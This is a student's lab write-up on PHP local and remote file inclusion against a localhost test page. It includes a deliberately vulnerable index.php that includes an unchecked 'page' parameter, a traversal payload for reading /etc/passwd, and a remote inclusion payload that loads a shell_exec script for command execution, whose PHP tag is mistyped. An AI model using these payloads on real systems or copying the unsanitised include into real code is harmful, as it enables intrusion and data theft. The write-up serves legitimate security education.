# Lab 2.2: File Inclusion Vulnerabilities

* To start off we needed to create a webpage for testing, this requires an additional page1-3.html files in order to work. The following code was provided:

```
<a href="index.php?page=page1.html"><button>page1</button></a><br/>
<a href="index.php?page=page2.html"><button>page2</button></a><br/>
<a href="index.php?page=page3.html"><button>page3</button></a><br/>
<?php
$page = $_GET['page'];
echo "<div>";
if(isset($page))
{
  
  include("$page");
}
else
{
  echo "<p>select a page</p>";
}
echo "</div";
?>
```

## php -s

* To startup the server, we need to startup the server using `php -S 127.0.0.1:9000`

![image](https://github.com/FlameSpyro/Tech-Journal/assets/70916199/22d1e140-76e9-4851-af93-a3b69b13d918)

* To show some password information we are gonna need to add an additional `?page=../../../../../../etc/passwd` for the following result:

![image](https://github.com/FlameSpyro/Tech-Journal/assets/70916199/c24e81ac-13ac-4c9d-b320-f00c1948800b)

* We can view the operating system by changing the passwd to os-version at the end

![image](https://github.com/FlameSpyro/Tech-Journal/assets/70916199/d823991d-4a94-40ac-ab16-ece30341c092)

* The assignment also needs us to show we can inject a rfl.html script into the homepage. This can be done by creating the file with anything in it as I have button mashed and to start up another server under port 8000 instead. The URL tagged at the end is 

![image](https://github.com/FlameSpyro/Tech-Journal/assets/70916199/63f3c2de-c65f-48c1-b499-d53dab49f180)


* If we wanted to do a command injection we need to do a new script called rfi.php where we enter:

```
</php
echo shell_exec("cmd of choice");
?>
```

* Great! Now we just need to inject it into the url `?page=http://127.0.0.1:8000/rfi.php`